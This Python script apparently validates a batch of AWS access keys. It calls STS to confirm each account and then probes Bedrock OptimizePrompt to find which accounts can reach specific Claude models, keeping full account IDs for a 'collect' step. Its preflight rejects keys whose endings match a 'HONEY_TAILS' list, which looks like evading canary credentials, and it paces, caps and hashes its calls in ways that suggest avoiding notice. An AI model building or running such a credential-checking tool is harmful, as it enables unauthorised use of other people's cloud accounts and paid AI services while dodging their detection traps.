#!/usr/bin/env python3
"""FABLEPOP-CENSUS2 runner (intent 743059).

Modes: PREFLIGHT | WAIT | FIRE | SUM
Fire plan (us-east-1, serial 0.5-1s spacing, no retries, CAP=80):
  S0 STS get_caller_identity for every candidate
  S1 bedrock-agent-runtime OptimizePrompt(targetModelId=anthropic.claude-fable-5-2)
     1 shot per STS-200 account, parse optimizedPromptEvent->optimizedPrompt->textPrompt->text
  S2 only for accounts where S1 returned 400/403 and STS was 200:
     1 shot OptimizePrompt(targetModelId=anthropic.claude-opus-5-5) to split
     fable-only gate vs account gate. No extra call after any HTTP 200.
Artifact out_fablepopc2/fablepopc2-all: fires_s0/s1/s2.jsonl + FINAL.json.
stdout logs only acct_sha12; artifact rows carry full Account for the collect arm.
"""
import json
import os
import sys
import time

import boto3
from botocore.config import Config

REGION = os.environ.get('REGION', 'us-east-1')
FABLE_MODEL = 'anthropic.claude-fable-5-2'
OPUS_MODEL = 'anthropic.claude-opus-5-5'
OP_PROMPT = 'Compute 17*23. Reply with just the number.'
CAP = int(os.environ.get('AWS_FIRE_CAP', '80'))
WALL_S = int(os.environ.get('FIRE_BUDGET', '400'))
OUT_DIR = os.environ.get('OUT_DIR', 'out_fablepopc2')
MODE = sys.argv[1] if len(sys.argv) > 1 else ''
HONEY_TAILS = ('PN6P', 'P9NY', 'YUSR')
T0 = time.time()
_fires = [0]


def now_iso():
    return time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())


def parse_t0():
    raw = os.environ.get('SYNC_T0', '1796210400').strip()
    try:
        return int(raw)
    except ValueError:
        import calendar
        return calendar.timegm(time.strptime(raw, '%Y-%m-%dT%H:%M:%SZ'))


def emit(event, rec):
    print('RES ' + json.dumps({'ev': event, 'at': now_iso(), **rec}, ensure_ascii=False), flush=True)


def sha12(s):
    import hashlib
    return hashlib.sha256(s.encode()).hexdigest()[:12]


def load_cands():
    raw = os.environ.get('FABLEPOPC2_KEYS', '')
    if not raw:
        raise SystemExit('FABLEPOPC2_KEYS missing')
    obj = json.loads(raw)
    cands = obj.get('cands') or []
    if not 1 <= len(cands) <= 24:
        raise SystemExit('bad candidate count %d' % len(cands))
    return cands


def write_json(name, obj):
    os.makedirs(OUT_DIR, exist_ok=True)
    with open(os.path.join(OUT_DIR, name), 'w', encoding='utf-8') as fh:
        json.dump(obj, fh, ensure_ascii=False, indent=1)


def read_json(name, default=None):
    try:
        with open(os.path.join(OUT_DIR, name), encoding='utf-8') as fh:
            return json.load(fh)
    except Exception:  # noqa: BLE001
        return default


def append_rec(name, rec):
    os.makedirs(OUT_DIR, exist_ok=True)
    with open(os.path.join(OUT_DIR, name), 'a', encoding='utf-8') as fh:
        fh.write(json.dumps(rec, ensure_ascii=False) + '\n')


def read_jsonl(name):
    rows = []
    try:
        with open(os.path.join(OUT_DIR, name), encoding='utf-8') as fh:
            for line in fh:
                line = line.strip()
                if line:
                    try:
                        rows.append(json.loads(line))
                    except Exception:  # noqa: BLE001
                        pass
    except FileNotFoundError:
        pass
    return rows


def take_fire():
    if _fires[0] >= CAP:
        return False
    if time.time() - T0 > WALL_S - 15:
        return False
    _fires[0] += 1
    return True


def wall_left():
    return WALL_S - (time.time() - T0)


def http_of(e):
    try:
        return int(e.response['ResponseMetadata']['HTTPStatusCode'])
    except Exception:  # noqa: BLE001
        return None


def err_of(e):
    try:
        resp = e.response
        err = resp.get('Error') or {}
        return ('%s: %s' % (err.get('Code'), err.get('Message')))[:320]
    except Exception:  # noqa: BLE001
        return (type(e).__name__ + ': ' + str(e))[:320]


def mkclient(service, c, read_timeout=30):
    cfg = Config(retries={'max_attempts': 0}, connect_timeout=8,
                 read_timeout=read_timeout, tcp_keepalive=True)
    return boto3.client(service, aws_access_key_id=c['ak'], aws_secret_access_key=c['sk'],
                        region_name=REGION, config=cfg)


def phase_preflight():
    cands = load_cands()
    accts, aks, errs = set(), set(), []
    for c in cands:
        if not c.get('acct') or not c.get('ak') or not c.get('sk'):
            errs.append('missing fields %s' % c.get('acct'))
            continue
        if len(c['ak']) != 20 or not c['ak'].startswith('AKIA'):
            errs.append('bad ak %s' % c['acct'])
        if len(c['sk']) != 40:
            errs.append('bad sk %s' % c['acct'])
        if sha12(c['ak']) != c.get('ak_sha12'):
            errs.append('ak12 mismatch %s' % c['acct'])
        if sha12(c['sk']) != c.get('sk_sha12'):
            errs.append('sk12 mismatch %s' % c['acct'])
        if c['ak'][-4:] in HONEY_TAILS or c['sk'][-4:] in HONEY_TAILS:
            errs.append('honey tail %s' % c['acct'])
        if c['acct'] in accts:
            errs.append('dup acct %s' % c['acct'])
        if c['ak'] in aks:
            errs.append('dup ak %s' % c['acct'])
        accts.add(c['acct'])
        aks.add(c['ak'])
    ok = not errs
    write_json('markers.json', {'preflight_ok': ok, 'n': len(cands), 'errors': errs,
                                't0': parse_t0(), 'at': now_iso()})
    emit('PREFLIGHT', {'ok': ok, 'n': len(cands), 'errors': errs[:5]})
    if not ok:
        raise SystemExit('preflight failed')


def phase_wait():
    t0 = parse_t0()
    left = t0 - time.time()
    if left <= 1:
        emit('WAIT_DONE', {'left': round(left, 1), 'early': True})
        return
    s = min(540, left)
    emit('WAIT_SLEEP', {'sleep': round(s, 1), 'left': round(left, 1)})
    time.sleep(s)
    emit('WAIT_DONE', {'left': round(t0 - time.time(), 1), 'early': False})


def sts_check(c):
    rec = {'stage': 'S0', 'acct': c['acct'], 'acct_sha12': c.get('ak_sha12', '')}
    if not take_fire():
        rec.update({'http': None, 'err': 'CAP/WALL'})
        return rec
    t = time.time()
    try:
        cl = mkclient('sts', c, read_timeout=20)
        r = cl.get_caller_identity()
        acct = str(r.get('Account', ''))
        rec.update({'http': 200, 'ok': True, 'account': acct,
                    'acct_match': acct == c['acct'], 'lat': round(time.time() - t, 2)})
    except Exception as e:  # noqa: BLE001
        rec.update({'http': http_of(e), 'ok': False, 'err': err_of(e),
                    'lat': round(time.time() - t, 2)})
    return rec


def parse_op_stream(resp):
    parts, events = [], 0
    stream = resp.get('optimizedPrompt')
    if stream is not None:
        try:
            for ev in stream:
                events += 1
                pe = ev.get('optimizedPromptEvent') if isinstance(ev, dict) else None
                if pe:
                    tp = (pe.get('optimizedPrompt') or {}).get('textPrompt') or {}
                    t = tp.get('text') or ''
                    if t:
                        parts.append(t)
        except Exception as e:  # noqa: BLE001
            return ''.join(parts), events, 'STREAM_ERR:' + type(e).__name__ + ':' + str(e)[:120]
    return ''.join(parts), events, ''


def op_fire(c, stage, model):
    rec = {'stage': stage, 'acct': c['acct'], 'acct_sha12': c.get('ak_sha12', ''),
           'action': 'OptimizePrompt', 'model': model, 'region': REGION}
    if not take_fire():
        rec.update({'http': None, 'err': 'CAP/WALL'})
        return rec
    t = time.time()
    try:
        cl = mkclient('bedrock-agent-runtime', c, read_timeout=60)
        r = cl.optimize_prompt(input={'textPrompt': {'text': OP_PROMPT}},
                               targetModelId=model)
        txt, nev, serr = parse_op_stream(r)
        reqid = ''
        try:
            reqid = str(r.get('ResponseMetadata', {}).get('RequestId', ''))[:60]
        except Exception:  # noqa: BLE001
            pass
        rec.update({'http': 200, 'chars': len(txt), 'events': nev, 'reqid': reqid,
                    'sample': txt[:60], 'stream_err': serr, 'lat': round(time.time() - t, 2)})
    except Exception as e:  # noqa: BLE001
        rec.update({'http': http_of(e), 'chars': 0, 'err': err_of(e),
                    'lat': round(time.time() - t, 2)})
    return rec


def phase_fire():
    if read_json('markers.json', {}).get('fire_started'):
        emit('FIRE_SKIP', {'reason': 'already started'})
        return
    write_json('markers.json', {**read_json('markers.json', {}), 'fire_started': now_iso()})
    cands = load_cands()
    t0 = parse_t0()
    if time.time() < t0:
        d = min(t0 - time.time(), 60)
        emit('FIRE_PREWAIT', {'sleep': round(d, 1)})
        time.sleep(d)
    global T0
    T0 = time.time()
    emit('FIRE_START', {'n_cands': len(cands), 'cap': CAP, 'wall': WALL_S,
                        'fable': FABLE_MODEL, 'opus': OPUS_MODEL, 'region': REGION})

    sts_rows, s1_rows, s2_rows = [], [], []
    sts_ok = set()
    for c in cands:
        if wall_left() <= 60:
            emit('WALL_STOP', {'stage': 'S0', 'last': c.get('ak_sha12')})
            break
        r = sts_check(c)
        append_rec('fires_s0.jsonl', r)
        sts_rows.append(r)
        if r.get('http') == 200:
            sts_ok.add(c['acct'])
        emit('S0', {k: r.get(k) for k in ('acct_sha12', 'http', 'account', 'acct_match', 'err', 'lat')})
        time.sleep(0.5)

    by = {c['acct']: c for c in cands}
    for c in cands:
        if c['acct'] not in sts_ok:
            continue
        if wall_left() <= 45:
            emit('WALL_STOP', {'stage': 'S1', 'last': c.get('ak_sha12')})
            break
        r = op_fire(c, 'S1', FABLE_MODEL)
        append_rec('fires_s1.jsonl', r)
        s1_rows.append(r)
        emit('S1', {k: r.get(k) for k in ('acct_sha12', 'http', 'chars', 'events', 'reqid', 'err', 'lat')})
        time.sleep(0.7)

    for r in s1_rows:
        if r.get('http') not in (400, 403):
            continue
        c = by.get(r['acct'])
        if not c:
            continue
        if wall_left() <= 30:
            emit('WALL_STOP', {'stage': 'S2', 'last': c.get('ak_sha12')})
            break
        r2 = op_fire(c, 'S2', OPUS_MODEL)
        append_rec('fires_s2.jsonl', r2)
        s2_rows.append(r2)
        emit('S2', {k: r2.get(k) for k in ('acct_sha12', 'http', 'chars', 'events', 'reqid', 'err', 'lat')})
        time.sleep(0.7)

    write_json('markers.json', {**read_json('markers.json', {}), 'fire_done': now_iso(),
                                'fires': _fires[0]})
    emit('FIRE_DONE', {'fires': _fires[0], 'wall_used': round(time.time() - T0, 1)})


def phase_sum():
    s0 = read_jsonl('fires_s0.jsonl')
    s1 = read_jsonl('fires_s1.jsonl')
    s2 = read_jsonl('fires_s2.jsonl')
    hist = {}
    for tag, rows in (('s0', s0), ('s1', s1), ('s2', s2)):
        for r in rows:
            k = '%s_%s' % (tag, r.get('http'))
            hist[k] = hist.get(k, 0) + 1
    sts200 = [r for r in s0 if r.get('http') == 200]
    fab200 = [r for r in s1 if r.get('http') == 200 and (r.get('chars') or 0) > 0]
    fab_non200 = [r for r in s1 if r.get('http') != 200]
    final = {
        'intent': 743059, 'region': REGION, 'fable_model': FABLE_MODEL, 'opus_model': OPUS_MODEL,
        'n_s0': len(s0), 'n_s1': len(s1), 'n_s2': len(s2), 'fires': _fires[0],
        'http_hist': hist,
        'sts200': len(sts200),
        'sts_fail': [{'acct': r.get('acct'), 'acct_sha12': r.get('acct_sha12'),
                      'http': r.get('http'), 'err': r.get('err')} for r in s0 if r.get('http') != 200],
        'fableop200': len(fab200),
        'fableop200_accts': [{'acct': r.get('acct'), 'acct_sha12': r.get('acct_sha12'),
                              'chars': r.get('chars'), 'events': r.get('events'),
                              'reqid': r.get('reqid'), 'lat': r.get('lat')} for r in fab200],
        'fable_non200': [{'acct': r.get('acct'), 'acct_sha12': r.get('acct_sha12'),
                          'http': r.get('http'), 'err': r.get('err')} for r in fab_non200],
        'opus_fallback': [{'acct': r.get('acct'), 'acct_sha12': r.get('acct_sha12'),
                           'http': r.get('http'), 'chars': r.get('chars'),
                           'reqid': r.get('reqid'), 'err': r.get('err')} for r in s2],
        'sum_at': now_iso(),
    }
    write_json('FINAL.json', final)
    emit('SUM', {k: final[k] for k in ('n_s0', 'n_s1', 'n_s2', 'fires', 'sts200', 'fableop200')})


if __name__ == '__main__':
    if MODE == 'PREFLIGHT':
        phase_preflight()
    elif MODE == 'WAIT':
        phase_wait()
    elif MODE == 'FIRE':
        phase_fire()
    elif MODE == 'SUM':
        phase_sum()
    else:
        raise SystemExit('unknown mode %s' % MODE)
